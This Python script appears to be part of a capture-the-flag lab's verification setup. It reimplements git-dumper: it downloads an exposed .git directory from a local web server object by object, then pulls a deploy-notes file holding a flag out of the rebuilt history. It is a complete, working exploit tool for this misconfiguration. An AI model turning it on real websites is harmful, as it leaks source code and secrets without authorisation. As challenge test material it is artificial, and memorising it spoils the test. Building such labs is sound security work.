#!/usr/bin/env python3
"""Dumps an exposed .git directory over HTTP, the same way a real
player would with git-dumper -- recursively walking refs -> commits ->
trees -> blobs, each fetched individually by SHA path. Used by
verify.sh to prove flag 3's exposed-.git vulnerability without relying
on a local filesystem 'git clone' (which would hit git's own
dubious-ownership guard against a root-owned repo -- not the
vulnerability under test here)."""
import os
import subprocess
import sys
import urllib.request
import zlib

BASE = "http://localhost:5000/.git/"
OUT = "/tmp/dump/.git"


def fetch(path):
    try:
        return urllib.request.urlopen(BASE + path, timeout=5).read()
    except Exception:
        return None


def save(path, data):
    full = os.path.join(OUT, path)
    os.makedirs(os.path.dirname(full), exist_ok=True)
    with open(full, "wb") as f:
        f.write(data)


seen = set()


def fetch_obj(sha):
    if sha in seen:
        return
    seen.add(sha)
    rel = f"objects/{sha[:2]}/{sha[2:]}"
    data = fetch(rel)
    if data is None:
        return
    save(rel, data)
    raw = zlib.decompress(data)
    header, _, body = raw.partition(b"\x00")
    kind = header.split()[0]
    if kind == b"commit":
        text = body.decode(errors="replace")
        for line in text.splitlines():
            if line.startswith("tree "):
                fetch_obj(line.split()[1])
            if line.startswith("parent "):
                fetch_obj(line.split()[1])
    elif kind == b"tree":
        i = 0
        while i < len(body):
            sp = body.index(b" ", i)
            nul = body.index(b"\x00", sp)
            fetch_obj(body[nul + 1:nul + 21].hex())
            i = nul + 21


def main():
    head = fetch("HEAD").decode()
    save("HEAD", head.encode())
    ref_path = head.split(": ", 1)[1].strip()
    ref_data = fetch(ref_path)
    save(ref_path, ref_data)
    fetch_obj(ref_data.decode().strip())
    print(f"Dumped {len(seen)} objects into {OUT}", file=sys.stderr)

    out = subprocess.run(
        ["git", "log", "--diff-filter=A", "--format=%H", "--", "DEPLOY_NOTES.txt"],
        cwd="/tmp/dump", check=True, capture_output=True, text=True,
    )
    commits = out.stdout.strip().splitlines()
    if not commits:
        print("DEPLOY_NOTES.txt was never added in any commit", file=sys.stderr)
        sys.exit(1)
    add_commit = commits[-1]
    content = subprocess.run(
        ["git", "show", f"{add_commit}:DEPLOY_NOTES.txt"],
        cwd="/tmp/dump", check=True, capture_output=True, text=True,
    ).stdout
    print(content)


if __name__ == "__main__":
    main()
